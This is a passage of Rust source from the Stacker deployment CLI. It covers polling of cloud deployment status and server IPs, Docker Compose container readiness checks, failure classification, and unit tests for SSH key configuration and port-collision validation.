/// (IP, SSH user, port, name) from the Stacker server API.
///
/// First polls the deployment status until it reaches a terminal state (or a
/// timeout is reached), then retries fetching the server IP — because the IP
/// may be assigned a few seconds after the deployment status flips to
/// "completed".
fn resolve_saved_stacker_base_url(context: &str) -> Result<(String, StoredCredentials), CliError> {
    let cred_manager = CredentialsManager::with_default_store();
    let creds = cred_manager.require_valid_token(context)?;
    let raw_base_url = creds
        .server_url
        .as_deref()
        .unwrap_or(stacker_client::DEFAULT_STACKER_URL);
    let base_url = crate::cli::install_runner::normalize_stacker_server_url(raw_base_url);
    Ok((base_url, creds))
}

fn fetch_server_for_project(
    project_id: i32,
    target: DeployTarget,
    preferred_server_name: Option<&str>,
    force_new: bool,
) -> Result<Option<stacker_client::ServerInfo>, Box<dyn std::error::Error>> {
    use std::time::Duration;

    let (base_url, creds) = resolve_saved_stacker_base_url("server lookup")?;

    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()?;

    rt.block_on(async {
        let client = StackerClient::new_for_target(&base_url, &creds.access_token, target.clone());

        // Phase 1: wait for the deployment to reach a terminal state.
        // The watch_cloud_deployment may have timed out, so the deployment
        // could still be running.  We give it another 10 minutes here.
        let deploy_poll = Duration::from_secs(10);
        let deploy_timeout = Duration::from_secs(600);
        let deploy_start = std::time::Instant::now();
        let mut fallback_server_ip: Option<String> = None;
        let mut deployment_failed = false;

        loop {
            match client.get_deployment_status_by_project(project_id).await {
                Ok(Some(info)) if is_terminal(&info.status) => {
                    fallback_server_ip = fallback_server_ip.or_else(|| {
                        info.status_message
                            .as_deref()
                            .and_then(extract_ipv4_from_text)
                    });
                    deployment_failed = info.status != "completed";
                    if deployment_failed {
                        eprintln!(
                            "  Deployment #{} finished with status '{}' — server IP may not be available.",
                            info.id, info.status
                        );
                    }
                    break;
                }
                Ok(Some(info)) => {
                    fallback_server_ip = fallback_server_ip.or_else(|| {
                        info.status_message
                            .as_deref()
                            .and_then(extract_ipv4_from_text)
                    });
                    if deploy_start.elapsed() > deploy_timeout {
                        eprintln!(
                            "  Deployment #{} still '{}' after extended wait — saving what we have.",
                            info.id, info.status
                        );
                        break;
                    }
                    eprintln!(
                        "  Deployment still in progress ({}), waiting for deployment to finish...",
                        info.status_message
                            .as_deref()
                            .unwrap_or(&info.status),
                    );
                    tokio::time::sleep(deploy_poll).await;
                }
                _ => break, // no deployment info available
            }
        }

        // Phase 2: deployment is terminal (or timed out) — poll for the server IP.
        // When the deployment failed, skip the retry loop — no point waiting for
        // an IP when provisioning failed.
        let ip_retries = if deployment_failed { 1 } else { 6 };
        let ip_delay = Duration::from_secs(10);

        for attempt in 0..ip_retries {
            let servers = client.list_servers().await?;

            let server = choose_server_for_project(servers, project_id, preferred_server_name, force_new);

            match server {
                Some(ref s) if s.srv_ip.is_some() => {
                    return Ok(server);
                }
                Some(mut s) if fallback_server_ip.is_some() => {
                    s.srv_ip = fallback_server_ip.clone();
                    return Ok(Some(s));
                }
                Some(_) if attempt < ip_retries - 1 => {
                    eprintln!(
                        "  Server found but IP not yet assigned (attempt {}/{}), retrying in {}s...",
                        attempt + 1,
                        ip_retries,
                        ip_delay.as_secs(),
                    );
                    tokio::time::sleep(ip_delay).await;
                }
                Some(s) => {
                    return Ok(Some(s));
                }
                None if attempt < ip_retries - 1 => {
                    eprintln!(
                        "  No server found for project {} (attempt {}/{}), retrying in {}s...",
                        project_id,
                        attempt + 1,
                        ip_retries,
                        ip_delay.as_secs(),
                    );
                    tokio::time::sleep(ip_delay).await;
                }
                None => {
                    return Ok(None);
                }
            }
        }

        Ok(None)
    })
}

fn server_has_ip(server: &stacker_client::ServerInfo) -> bool {
    server
        .srv_ip
        .as_deref()
        .map(str::trim)
        .is_some_and(|ip| !ip.is_empty())
}

fn choose_server_for_project(
    servers: Vec<stacker_client::ServerInfo>,
    project_id: i32,
    preferred_server_name: Option<&str>,
    force_new: bool,
) -> Option<stacker_client::ServerInfo> {
    let mut matching: Vec<stacker_client::ServerInfo> = servers
        .into_iter()
        .filter(|server| server.project_id == project_id)
        .collect();

    // When --force-new is set, prefer the most recently created server
    // (highest id) to avoid picking a stale server from a previous deploy.
    if force_new && matching.len() > 1 {
        matching.sort_by(|a, b| b.id.cmp(&a.id));
        return matching.into_iter().next();
    }

    if let Some(preferred_name) = preferred_server_name
        .map(str::trim)
        .filter(|name| !name.is_empty())
    {
        if let Some(position) = matching.iter().position(|server| {
            server.name.as_deref() == Some(preferred_name) && server_has_ip(server)
        }) {
            return Some(matching.remove(position));
        }

        if let Some(position) = matching
            .iter()
            .position(|server| server.name.as_deref() == Some(preferred_name))
        {
            return Some(matching.remove(position));
        }
    }

    if let Some(position) = matching.iter().position(server_has_ip) {
        return Some(matching.remove(position));
    }

    matching.into_iter().next()
}

// ── Local container health-check after `docker compose up` ───

/// Poll `docker compose ps` until all containers are running/healthy
/// or a timeout is reached.
///
/// The readiness result is the deploy's verdict (BUGS.md #50): `compose up`
/// accepting the files says nothing about whether anything serves. Returns
/// `Completed` when ready and `LocalNotReady` when the timeout expires —
/// never a silent `Ok` after a failure.
///
/// `STACKER_LOCAL_WATCH_TIMEOUT_SECS` overrides the wait (default 120s) —
/// used by the tests to keep a timeout case fast.
fn watch_local_containers(
    project_dir: &Path,
    config_file: Option<&str>,
    target_override: Option<&str>,
) -> Result<DeploymentWatchOutcome, Box<dyn std::error::Error>> {
    use std::time::{Duration, Instant};

    let config_path = match config_file {
        Some(f) => project_dir.join(f),
        None => project_dir.join(DEFAULT_CONFIG_FILE),
    };
    // Read compose_file and the compose project name from the resolved local
    // target; fall back to .stacker/docker-compose.yml. The project name
    // matters: `docker compose ps` without `-p` looks in the project named
    // after the compose file's directory (`.stacker`), not in the project the
    // deploy just created with `-p` — so this check saw *nothing* and every
    // local deploy waited out the readiness timeout while its stack was fine
    // (BUGS.md #61).
    let config = StackerConfig::from_file(&config_path)
        .and_then(|config| config.with_resolved_deploy_target(target_override));
    let (compose_path, project_name) = match &config {
        Ok(config) => {
            let output_dir = project_dir.join(OUTPUT_DIR);
            let path = match &config.deploy.compose_file {
                Some(existing) => {
                    let p = project_dir.join(existing);
                    if p.exists() {
                        p
                    } else {
                        output_dir.join("docker-compose.yml")
                    }
                }
                None => output_dir.join("docker-compose.yml"),
            };
            (
                path,
                Some(crate::cli::install_runner::local_compose_project_name(
                    config,
                )),
            )
        }
        Err(_) => (
            project_dir.join(OUTPUT_DIR).join("docker-compose.yml"),
            None,
        ),
    };

    if !compose_path.exists() {
        return Ok(DeploymentWatchOutcome::Unknown);
    }

    let compose_str = compose_path.to_string_lossy().to_string();
    let executor = ShellExecutor;
    let timeout = Duration::from_secs(
        std::env::var("STACKER_LOCAL_WATCH_TIMEOUT_SECS")
            .ok()
            .and_then(|v| v.trim().parse().ok())
            .filter(|secs: &u64| *secs > 0)
            .unwrap_or(120),
    );
    let poll = Duration::from_secs(3);
    let start = Instant::now();

    let spin = progress::spinner("Checking container health...");
    let mut last_states: Option<String> = None;

    loop {
        let args = compose_ps_args(project_name.as_deref(), &compose_str, "json");
        if let Ok(output) = executor.execute("docker", &args) {
            if output.success() {
                let stdout = output.stdout.trim();
                if !stdout.is_empty() {
                    match parse_container_statuses(stdout) {
                        Some((running, total)) if total > 0 => {
                            // Show what every container is doing, not only
                            // the count of running ones: `starting`,
                            // `restarting`, `exited` as they happen is what
                            // tells the user what the stack is doing while
                            // they wait (BUGS.md #61).
                            let states =
                                describe_container_states(stdout).unwrap_or_else(String::new);
                            progress::update_health_with_detail(&spin, running, total, &states);
                            last_states = Some(states);
                            if running == total {
                                progress::finish_success(
                                    &spin,
                                    &format!("All {}/{} containers running", running, total),
                                );
                                // Show container summary
                                print_container_summary(
                                    &compose_str,
                                    project_name.as_deref(),
                                    &executor,
                                );
                                return Ok(DeploymentWatchOutcome::Completed);
                            }
                        }
                        _ => {
                            progress::update_health_with_detail(
                                &spin,
                                0,
                                0,
                                "waiting for the containers to appear",
                            );
                        }
                    }
                }
            }
        }

        if start.elapsed() > timeout {
            // The readiness result decides the headline: nothing is serving,
            // so this is a failed deploy, and the next line is how to see why.
            progress::finish_error(
                &spin,
                "Local deployment failed — containers never became ready",
            );
            eprintln!(
                "    last seen: {}",
                last_states.unwrap_or_else(|| "no containers reported".to_string())
            );
            eprintln!("  See why with: stacker logs");
            return Ok(DeploymentWatchOutcome::LocalNotReady);
        }

        std::thread::sleep(poll);
    }
}

/// `docker compose ps` arguments for the project the deploy created.
///
/// Without `-p <project>`, compose looks in the project named after the
/// compose file's directory (` .stacker`) and reports nothing at all — the
/// readiness check saw empty output while the stack was running (BUGS.md
/// #61).
fn compose_ps_args<'a>(
    project_name: Option<&'a str>,
    compose_str: &'a str,
    format: &'a str,
) -> Vec<&'a str> {
    let mut args = vec!["compose"];
    if let Some(name) = project_name {
        args.push("-p");
        args.push(name);
    }
    args.push("-f");
    args.push(compose_str);
    args.push("ps");
    args.push("--format");
    args.push(format);
    args
}

/// Parse `docker compose ps --format json` output and count running containers.
/// Returns `(running_count, total_count)`.
fn parse_container_statuses(json_str: &str) -> Option<(usize, usize)> {
    let containers = parse_container_list(json_str)?;

    let total = containers.len();
    let running = containers
        .iter()
        .filter(|c| {
            let state = c.get("State").and_then(|v| v.as_str()).unwrap_or("");
            state == "running"
        })
        .count();

    Some((running, total))
}

/// `docker compose ps --format json` output as parsed container objects:
/// either a JSON array or one JSON object per line, depending on the version.
fn parse_container_list(json_str: &str) -> Option<Vec<serde_json::Value>> {
    if json_str.trim_start().starts_with('[') {
        serde_json::from_str(json_str).ok()
    } else {
        // One JSON object per line
        Some(
            json_str
                .lines()
                .filter_map(|line| serde_json::from_str::<serde_json::Value>(line).ok())
                .collect(),
        )
    }
}

/// `app: running (healthy) · postgres: restarting` — what each container is
/// doing right now. The readiness poll shows this while it waits: seeing
/// `starting`/`restarting`/`exited` as they happen is what tells the user
/// what the stack is doing instead of a bare spinner (BUGS.md #61).
fn describe_container_states(json_str: &str) -> Option<String> {
    let containers = parse_container_list(json_str)?;
    if containers.is_empty() {
        return None;
    }
    let parts: Vec<String> = containers
        .iter()
        .map(|c| {
            let name = c
                .get("Service")
                .or_else(|| c.get("Name"))
                .and_then(|v| v.as_str())
                .unwrap_or("?");
            let state = c.get("State").and_then(|v| v.as_str()).unwrap_or("unknown");
            let health = c.get("Health").and_then(|v| v.as_str()).unwrap_or("");
            if health.is_empty() {
                format!("{}: {}", name, state)
            } else {
                format!("{}: {} ({})", name, state, health)
            }
        })
        .collect();
    Some(parts.join(" · "))
}

/// Print a brief container summary table.
fn print_container_summary(
    compose_str: &str,
    project_name: Option<&str>,
    executor: &dyn CommandExecutor,
) {
    let args = compose_ps_args(project_name, compose_str, "table");
    if let Ok(output) = executor.execute("docker", &args) {
        if output.success() && !output.stdout.trim().is_empty() {
            eprintln!();
            eprint!("{}", output.stdout);
        }
    }
}

// ── Cloud deployment status polling after remote deploy ──────

/// Terminal statuses — once reached, watching stops.
const TERMINAL_STATUSES: &[&str] = &["completed", "failed", "cancelled", "error", "paused"];

fn is_terminal(status: &str) -> bool {
    TERMINAL_STATUSES.iter().any(|s| *s == status)
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum DeploymentWatchOutcome {
    Completed,
    Failed(Box<DeploymentFailure>),
    /// A local deploy whose containers never became ready: `docker compose up`
    /// accepted the files, but nothing is serving. A failed deploy (BUGS.md
    /// #50) — unlike `Failed`, it still claims the active target, because the
    /// stack on this machine *is* the current state and `stacker logs` must
    /// resolve it to show why.
    LocalNotReady,
    /// Watch hit its own timeout while the deployment was still running —
    /// we don't know the outcome, so the CLI must not claim success.
    TimedOut,
    /// Watch could not determine an outcome (no credentials, no project id,
    /// polling unavailable). Not a failure: the deploy may well succeed.
    Unknown,
}

/// Everything the CLI needs to report *why* a remote deploy failed.
///
/// Carried out of `watch_cloud_deployment` so the exit code, the desktop
/// notification and the terminal verdict all reflect the real outcome —
/// previously the `Failed` verdict was read only to skip lock claiming and
/// the command still returned `Ok(())` (exit 0), which is the `--target
/// server` false-success bug.
#[derive(Debug, Clone, PartialEq, Eq)]
struct DeploymentFailure {
    deployment_id: i32,
    status: String,
    status_message: Option<String>,
    /// Stable machine-readable class from `available_options.error_kind`
    /// (shared contract `config/shared-fixtures/deploy-failure-payload.json`).
    /// `None` when the producer predates the contract — then we fall back to
    /// text-parsing `status_message` for known signatures.
    error_kind: Option<String>,
    err_description: Option<String>,
}

impl DeploymentFailure {
    /// Classify from a status API response, falling back to text parsing of
    /// the message for producers that predate `error_kind`.
    fn from_status_info(info: &stacker_client::DeploymentStatusInfo) -> Self {
        let error_kind = info.error_kind.clone().or_else(|| {
            // Legacy fallback: the install service didn't send available_options,
            // but the message still carries the docker bind signature.
            let message = info.status_message.as_deref().unwrap_or_default();
            let hints = crate::cli::install_runner::detect_port_conflicts_in_output(message, "");
            if hints.is_empty() {
                None
            } else {
                Some("port_conflict".to_string())
            }
        });

        Self {
            deployment_id: info.id,
            status: info.status.clone(),
            status_message: info.status_message.clone(),
            error_kind,
            err_description: info.err_description.clone(),
        }
    }

    /// One-line verdict for the terminal — shown even when the spinner's
    /// draw target is hidden (piped/CI runs).
    fn summary(&self) -> String {
        let mut line = format!(
            "Deployment #{} ended as '{}'",
            self.deployment_id, self.status
        );
        if let Some(kind) = &self.error_kind {
            line.push_str(&format!(" [{}]", kind));
        }
        if let Some(text) = &self.err_description {
            line.push_str(&format!("\n  {}", text));
        } else if let Some(message) = &self.status_message {
            // Fall back to the raw pipeline message (already truncated upstream).
            let short: String = message.chars().take(300).collect();
            line.push_str(&format!("\n  {}", short));
        }
        line
    }

    /// Reason string for `CliError::DeployFailed`.
    fn reason(&self) -> String {
        self.summary().replace('\n', " ")
    }
}

/// Watch remote deployment status until it reaches a terminal state.
fn watch_cloud_deployment(
    result: &DeployResult,
    force_new: bool,
) -> Result<DeploymentWatchOutcome, Box<dyn std::error::Error>> {
    use std::time::Duration;

    let (base_url, creds) = match resolve_saved_stacker_base_url("deployment status") {
        Ok(values) => values,
        Err(e) => {
            eprintln!("  Cannot watch deployment status: {}", e);
            eprintln!("  Run `stacker status --watch` later to check progress.");
            return Ok(DeploymentWatchOutcome::Unknown);
        }
    };

    let project_id = match result.project_id {
        Some(id) => id as i32,
        None => {
            eprintln!("  No project ID — run `stacker status --watch` to check progress.");
            return Ok(DeploymentWatchOutcome::Unknown);
        }
    };

    eprintln!();
    let spin = progress::spinner("Watching deployment progress...");

    let poll_interval = Duration::from_secs(5);
    let timeout = Duration::from_secs(600); // 10 min max watch

    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()?;

    rt.block_on(async {
        let client =
            StackerClient::new_for_target(&base_url, &creds.access_token, result.target.clone());
        let start = std::time::Instant::now();
        let mut last_status = String::new();
        let mut last_message: Option<String> = None;
        // For `--force-new` cloud deploys the server is created *during*
        // provisioning, so the pre-watch keypair save finds no server and
        // skips. Save the local backup keypair the moment the server first
        // appears here, so an interrupted watch (Ctrl-C / timeout) never
        // leaves a reachable server without a local key. Runs once.
        let mut keypair_saved = false;

        loop {
            if !keypair_saved && result.target == DeployTarget::Cloud {
                if let Ok(servers) = client.list_servers().await {
                    if let Some(server) = choose_server_for_project(
                        servers,
                        project_id,
                        result.server_name.as_deref(),
                        force_new,
                    ) {
                        match crate::console::commands::cli::ssh_key::ensure_local_backup_keypair(
                            server.id,
                        ) {
                            Ok(keypair) => {
                                eprintln!(
                                    "  ✓ Local SSH backup key saved: {}",
                                    keypair.private_key_path.display()
                                );
                                keypair_saved = true;
                            }
                            Err(err) => {
                                eprintln!("  ⚠ Could not save local backup SSH key: {}", err);
                                // Don't hammer on a persistent failure.
                                keypair_saved = true;
                            }
                        }
                    }
                }
            }

            match client.get_deployment_status_by_project(project_id).await {
                Ok(Some(info)) => {
                    let status_changed = info.status != last_status;
                    let message_changed = info.status_message != last_message;
                    if status_changed || message_changed {
                        let icon = progress::status_icon(&info.status);
                        progress::update_message(
                            &spin,
                            &format!(
                                "{} Deployment #{} — {}{}",
                                icon,
                                info.id,
                                info.status,
                                info.status_message
                                    .as_ref()
                                    .map(|m| format!(": {}", m))
                                    .unwrap_or_default(),
                            ),
                        );
                        last_status = info.status.clone();
                        last_message = info.status_message.clone();
                    }

                    if is_terminal(&info.status) {
                        if info.status == "completed" {
                            progress::finish_success(
                                &spin,
                                &format!("Deployment #{} completed", info.id),
                            );
                            return Ok(DeploymentWatchOutcome::Completed);
                        } else {
                            let failure = DeploymentFailure::from_status_info(&info);
                            // No echo here: the consumer below prints this
                            // summary once, right before the error.
                            progress::finish_error_no_echo(&spin, &failure.summary());
                            return Ok(DeploymentWatchOutcome::Failed(Box::new(failure)));
                        }
                    }
                }
                Ok(None) => {
                    if last_status.is_empty() {
                        progress::update_message(&spin, "Waiting for deployment to appear...");
                        last_status = "<none>".to_string();
                    }
                }
                Err(e) => {
                    progress::finish_success(
                        &spin,
                        "Deployment request accepted; live status polling unavailable",
                    );
                    eprintln!("  ⚠ Could not poll live deployment status: {}", e);
                    eprintln!("  Installation may still be in progress.");
                    eprintln!("  Run `stacker status --watch` to retry.");
                    return Ok(DeploymentWatchOutcome::Unknown);
                }
            }

            if start.elapsed() > timeout {
                progress::finish_error(&spin, "Watch timeout (10m) — deployment still in progress");
                eprintln!("  Run `stacker status --watch` to continue watching.");
                return Ok(DeploymentWatchOutcome::TimedOut);
            }

            tokio::time::sleep(poll_interval).await;
        }
    })
}

// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Tests
// ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

#[cfg(test)]
mod tests {
    use super::*;
    use crate::cli::credentials::FileCredentialStore;
    use crate::cli::install_runner::CommandOutput;
    use std::sync::Mutex;
    use tempfile::TempDir;

    // ── compose_env_keys ───────────────────────────────────────────────────

    /// The contract now carries a second kind. This reads it, so it must take
    /// the fields and ignore everything else: a volume name is not an
    /// environment variable, and turning one into a `${...}` reference would
    /// leave the compose asking for a value nothing supplies.
    #[test]
    fn compose_env_keys_takes_fields_and_ignores_volumes() {
        let mut config = crate::cli::config_parser::ConfigBuilder::new()
            .name("mixed")
            .app_image("nginx:1.27")
            .build()
            .expect("config builds");
        config.config_contract = serde_json::from_value(serde_json::json!({
            "services": {
                "db": {
                    "fields": { "POSTGRES_PASSWORD": { "mutability": "generated", "type": "alphanumeric" } },
                    "volumes": { "app_pgdata": { "mutability": "generated" } }
                },
                "ollama": {
                    "volumes": { "app_ollama": { "mutability": "fixed" } }
                }
            }
        }))
        .expect("contract deserializes");

        let keys = compose_env_keys(&config);

        assert!(keys.contains("POSTGRES_PASSWORD"), "the field is protected");
        assert!(
            !keys.contains("app_pgdata"),
            "a volume is not an env key: {keys:?}"
        );
        assert!(
            !keys.contains("app_ollama"),
            "a volume is not an env key: {keys:?}"
        );
    }

    // ── configured_user_public_key ─────────────────────────────────────────
    //
    // Everything except the HTTP call in authorize_configured_user_key(). The
    // cases below are the ones that actually broke in production: a key that
    // resolves to nothing, a .pub that is missing, and a config whose
    // deploy.cloud section is left unresolved because the file says
    // `target: server`.

    /// Write a stacker.yml (and optional .env) into a temp project dir.
    fn write_project(config: &str, env: Option<&str>) -> TempDir {
        let dir = TempDir::new().unwrap();
        std::fs::write(dir.path().join("stacker.yml"), config).unwrap();
        if let Some(env) = env {
            std::fs::write(dir.path().join(".env"), env).unwrap();
        }
        dir
    }

    const TEST_PUBLIC_KEY: &str =
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITESTKEYVALUE user@example.com";

    #[test]
    fn configured_user_public_key_returns_none_when_no_config_file() {
        let dir = TempDir::new().unwrap();

        let result =
            DeployCommand::configured_user_public_key(&dir.path().join("stacker.yml")).unwrap();

        assert!(result.is_none());
    }

    #[test]
    fn configured_user_public_key_returns_none_when_cloud_ssh_key_unset() {
        // Nothing configured means nothing to install — not an error.
        let dir = write_project(
            r#"
name: app
app:
    type: static
deploy:
    target: cloud
    cloud:
        provider: hetzner
        region: fsn1
"#,
            None,
        );

        let result =
            DeployCommand::configured_user_public_key(&dir.path().join("stacker.yml")).unwrap();

        assert!(result.is_none());
    }

    #[test]
    fn configured_user_public_key_reads_the_pub_file() {
        let dir = TempDir::new().unwrap();
        let key = dir.path().join("id_test");
        std::fs::write(&key, "PRIVATE").unwrap();
        // trailing newline must be trimmed — authorized_keys entries are per-line
        std::fs::write(
            PathBuf::from(format!("{}.pub", key.display())),
            format!("{}\n", TEST_PUBLIC_KEY),
        )
        .unwrap();
        std::fs::write(
            dir.path().join("stacker.yml"),
            format!(
                r#"
name: app
app:
    type: static
deploy:
    target: cloud
    cloud:
        provider: hetzner
        ssh_key: {}
"#,
                key.display()
            ),
        )
        .unwrap();

        let (pub_path, public_key) =
            DeployCommand::configured_user_public_key(&dir.path().join("stacker.yml"))
                .unwrap()
                .expect("key should be resolved");

        assert_eq!(public_key, TEST_PUBLIC_KEY);
        assert!(pub_path.ends_with("id_test.pub"));
    }

    #[test]
    fn configured_user_public_key_errors_when_pub_file_is_missing() {
        // The old behaviour printed a note and carried on, so a key the user
        // explicitly configured silently never reached authorized_keys.
        let dir = write_project(
            r#"
name: app
app:
    type: static
deploy:
    target: cloud
    cloud:
        provider: hetzner
        ssh_key: /nonexistent/path/to/key
"#,
            None,
        );

        let err = DeployCommand::configured_user_public_key(&dir.path().join("stacker.yml"))
            .expect_err("a configured key that cannot be read must fail");

        assert!(
            err.to_string().contains("could not be read"),
            "unexpected error: {}",
            err
        );
    }

    #[test]
    fn configured_user_public_key_errors_when_pub_file_is_empty() {
        let dir = TempDir::new().unwrap();
        let key = dir.path().join("id_empty");
        std::fs::write(PathBuf::from(format!("{}.pub", key.display())), "   \n").unwrap();
        std::fs::write(
            dir.path().join("stacker.yml"),
            format!(
                r#"
name: app
app:
    type: static
deploy:
    target: cloud
    cloud:
        provider: hetzner
        ssh_key: {}
"#,
                key.display()
            ),
        )
        .unwrap();

        let err = DeployCommand::configured_user_public_key(&dir.path().join("stacker.yml"))
            .expect_err("an empty .pub must fail");

        assert!(err.to_string().contains("is empty"), "unexpected: {}", err);
    }

    #[test]
    fn configured_user_public_key_resolves_vars_even_when_file_target_is_server() {
        // The regression that hid this for days: with `target: server` written
        // in the file, deploy.cloud is the inactive section and its ${VAR}s are
        // left alone. Loading with an explicit "cloud" target is what makes
        // ${BASE_PATH} resolve so the .pub is found at all.
        let dir = TempDir::new().unwrap();
        let key = dir.path().join("id_var");
        std::fs::write(
            PathBuf::from(format!("{}.pub", key.display())),
            TEST_PUBLIC_KEY,
        )
        .unwrap();
        std::fs::write(
            dir.path().join(".env"),
            format!("BASE_PATH={}\n", dir.path().display()),
        )
        .unwrap();
        std::fs::write(
            dir.path().join("stacker.yml"),
            r#"
name: app
app:
    type: static
env_file: .env
deploy:
    target: server
    server:
        host: 203.0.113.5
        user: root
    cloud:
        provider: hetzner
        ssh_key: ${BASE_PATH}/id_var
"#,
        )
        .unwrap();

        let (_, public_key) =
            DeployCommand::configured_user_public_key(&dir.path().join("stacker.yml"))
                .unwrap()
                .expect("cloud.ssh_key must resolve despite target: server");

        assert_eq!(public_key, TEST_PUBLIC_KEY);
    }

    /// `ps` must ask for the project the deploy created: without `-p`,
    /// compose looks in the project named after the compose file's directory
    /// and reports nothing at all (BUGS.md #61).
    #[test]
    fn compose_ps_args_pin_the_deploy_project() {
        let args = compose_ps_args(Some("hello"), "/x/.stacker/docker-compose.yml", "json");
        assert_eq!(
            args,
            vec![
                "compose",
                "-p",
                "hello",
                "-f",
                "/x/.stacker/docker-compose.yml",
                "ps",
                "--format",
                "json"
            ]
        );
        let without_project = compose_ps_args(None, "/x/docker-compose.yml", "json");
        assert_eq!(
            without_project,
            vec![
                "compose",
                "-f",
                "/x/docker-compose.yml",
                "ps",
                "--format",
                "json"
            ]
        );
    }

    /// While the readiness poll waits, it shows what each container is doing
    /// (BUGS.md #61): seeing `starting`/`restarting`/`exited` as they happen
    /// is the difference between a calm wait and a bare spinner.
    #[test]
    fn describe_container_states_shows_every_container() {
        let json = r#"[
            {"State":"running","Health":"healthy","Service":"app","Name":"hello-app-1"},
            {"State":"restarting","Service":"postgres","Name":"hello-postgres-1"}
        ]"#;
        assert_eq!(
            describe_container_states(json).as_deref(),
            Some("app: running (healthy) · postgres: restarting")
        );
    }

    /// Mock executor that records commands and returns configurable output.
    struct MockExecutor {
        calls: Mutex<Vec<(String, Vec<String>)>>,
        output: CommandOutput,
    }

    impl MockExecutor {
        fn success() -> Self {
            Self {
                calls: Mutex::new(Vec::new()),
                output: CommandOutput {
                    exit_code: 0,
                    stdout: "ok".to_string(),
                    stderr: String::new(),
                },
            }
        }
    }

    impl CommandExecutor for MockExecutor {
        fn execute(&self, program: &str, args: &[&str]) -> Result<CommandOutput, CliError> {
            self.calls.lock().unwrap().push((
                program.to_string(),
                args.iter().map(|s| s.to_string()).collect(),
            ));
            Ok(self.output.clone())
        }
    }

    /// Create a tempdir with a minimal stacker.yml for local deploy.
    fn setup_local_project(files: &[(&str, &str)]) -> TempDir {
        let dir = TempDir::new().unwrap();
        for (name, content) in files {
            let path = dir.path().join(name);
            if let Some(parent) = path.parent() {
                std::fs::create_dir_all(parent).unwrap();
            }
            std::fs::write(&path, content).unwrap();
        }
        dir
    }

    #[test]
    fn test_scn_004_compose_image_services_register_as_remote_secret_targets() {
        let dir = setup_local_project(&[(
            "docker-compose.yml",
            r#"
services:
  app:
    image: ghcr.io/example/device-api:1.0
  upload:
    image: ghcr.io/example/upload:1.0
    ports:
      - "8081:8080"
    environment:
      S3_BUCKET: "${S3_BUCKET}"
  worker:
    build: .
  nginx_proxy_manager:
    image: jc21/nginx-proxy-manager:latest
"#,
        )]);
        let config = StackerConfig {
            name: "device-api".to_string(),
            ..StackerConfig::default()
        };

        let services = extract_compose_secret_target_services(
            dir.path().join("docker-compose.yml").as_path(),
            &config,
        )
        .unwrap();
        let service_names = services
            .iter()
            .map(|service| service.name.as_str())
            .collect::<Vec<_>>();

        assert_eq!(service_names, vec!["upload"]);
        assert_eq!(services[0].image, "ghcr.io/example/upload:1.0");
        assert_eq!(services[0].ports, vec!["8081:8080"]);
    }

    // ── validate_cross_source_port_collisions ─────────────────────────────
    //
    // Regression: a stacker.yml `services:` entry of the same name as a compose
    // service is one service described twice, not two deploy sources colliding.
    // Port-only comparison blocked `stacker deploy` (and --dry-run) outright for
    // projects whose stacker.yml merely restates services the environment
    // compose file deploys (syncopia: grafana/rabbitmq/website).

    fn service_with_ports(
        name: &str,
        ports: &[&str],
    ) -> crate::cli::config_parser::ServiceDefinition {
        crate::cli::config_parser::ServiceDefinition {
            name: name.to_string(),
            image: format!("example/{name}:1.0"),
            ports: ports.iter().map(|port| port.to_string()).collect(),
            environment: Default::default(),
            volumes: Vec::new(),
            depends_on: Vec::new(),
            command: None,
            healthcheck: None,
            cap_add: Vec::new(),
            cap_drop: Vec::new(),
            privileged: false,
            platform: None,
            devices: Vec::new(),
            runtime: Default::default(),
        }
    }

    #[test]
    fn same_service_sharing_a_port_across_sources_is_not_a_collision() {
        let dir = setup_local_project(&[(
            "docker/prod/compose.yml",
            r#"
services:
  grafana:
    image: grafana/grafana:10.4
    ports:
      - "3000:3000"
  rabbitmq:
    image: rabbitmq:3-management
    ports:
      - "5673:5672"
      - "15672:15672"
  website:
    image: example/website:1.0
    ports:
      - "3001:3000"
"#,
        )]);
        let config = StackerConfig {
            name: "syncopia".to_string(),
            services: vec![
                service_with_ports("grafana", &["3000:3000"]),
                service_with_ports("rabbitmq", &["5673:5672", "15672:15672"]),
                service_with_ports("website", &["3001:3000"]),
            ],
            ..StackerConfig::default()
        };

        validate_cross_source_port_collisions(&config, &dir.path().join("docker/prod/compose.yml"))
            .expect("the same service in both files is described twice, not deployed twice");
    }

    #[test]
    fn different_services_sharing_a_port_across_sources_are_a_collision() {
        let dir = setup_local_project(&[(
            "docker/prod/compose.yml",
            r#"
services:
  grafana:
    image: grafana/grafana:10.4
    ports:
      - "3000:3000"
"#,
        )]);
        let config = StackerConfig {
            name: "syncopia".to_string(),
            services: vec![service_with_ports("website", &["3000:3000"])],
            ..StackerConfig::default()
        };

        let err = validate_cross_source_port_collisions(
            &config,
            &dir.path().join("docker/prod/compose.yml"),
        )
        .expect_err("two different services cannot share one host port");
        let message = err.to_string();
        assert!(message.contains("Host-port collision"), "{message}");
        assert!(message.contains("3000"), "{message}");
    }

    #[test]
    fn app_ports_against_the_compose_app_service_are_not_a_collision() {
        // `app` is the conventional name of the main compose service, and
        // stacker.yml `app.ports` describes that very service.
        let dir = setup_local_project(&[(
            "docker/prod/compose.yml",
            r#"
services:
  app:
    image: example/app:1.0
    ports:
      - "8080:8080"
"#,
        )]);
        let config = StackerConfig {
            name: "syncopia".to_string(),
            app: crate::cli::config_parser::AppSource {
                ports: vec!["8080:8080".to_string()],
                ..Default::default()
            },
            ..StackerConfig::default()
        };

        validate_cross_source_port_collisions(&config, &dir.path().join("docker/prod/compose.yml"))
            .expect("stacker.yml app.ports restates the compose app service");
    }

    fn minimal_config_yaml() -> String {
        "name: test-app\napp:\n  type: static\n  path: .\n".to_string()
    }

    fn cloud_config_yaml() -> String {
        "name: test-app\napp:\n  type: static\n  path: .\ndeploy:\n  target: cloud\n  cloud:\n    provider: hetzner\n    region: eu-central\n    size: cpx11\n".to_string()
    }

    fn server_config_yaml() -> String {
        "name: test-app\napp:\n  type: static\n  path: .\ndeploy:\n  target: server\n  server:\n    host: 1.2.3.4\n    user: root\n    port: 22\n".to_string()
    }

    // ── Tests ────────────────────────────────────────

